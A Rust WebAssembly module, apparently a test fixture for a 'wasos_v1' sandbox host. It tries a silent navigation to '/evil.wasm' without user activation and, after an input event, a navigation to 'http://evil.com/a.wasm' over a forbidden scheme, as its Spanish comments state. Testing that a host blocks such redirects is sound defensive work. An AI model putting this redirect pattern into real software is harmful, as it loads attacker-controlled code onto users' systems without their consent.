#![no_std]

use core::panic::PanicInfo;

#[panic_handler]
fn panic(_: &PanicInfo) -> ! {
    loop {}
}

#[link(wasm_import_module = "wasos_v1")]
unsafe extern "C" {
    fn surface_present(ptr: i32, width: i32, height: i32) -> i32;
    fn input_poll(out_ptr: i32) -> i32;
    fn nav_request(ptr: i32, len: i32, mode: i32) -> i32;
}

static mut FB: [u32; 64 * 64] = [0xFF202080; 64 * 64];

#[unsafe(no_mangle)]
pub extern "C" fn wasos_init(_w: i32, _h: i32) {}

#[unsafe(no_mangle)]
pub extern "C" fn wasos_frame(_dt_ms: i32) {
    let mut ev = [0u32; 4];
    let silent = b"/evil.wasm";
    let bad_scheme = b"http://evil.com/a.wasm";
    // SAFETY: Módulo Wasm de un solo hilo intentando redirección silenciosa y esquema prohibido.
    unsafe {
        // Intento silencioso sin activación previa del usuario.
        let _ = nav_request(silent.as_ptr() as i32, silent.len() as i32, 0);

        while input_poll(ev.as_mut_ptr() as i32) == 1 {
            if ev[0] == 4 {
                let _ = nav_request(bad_scheme.as_ptr() as i32, bad_scheme.len() as i32, 0);
            }
        }
        surface_present(core::ptr::addr_of!(FB) as i32, 64, 64);
    }
}
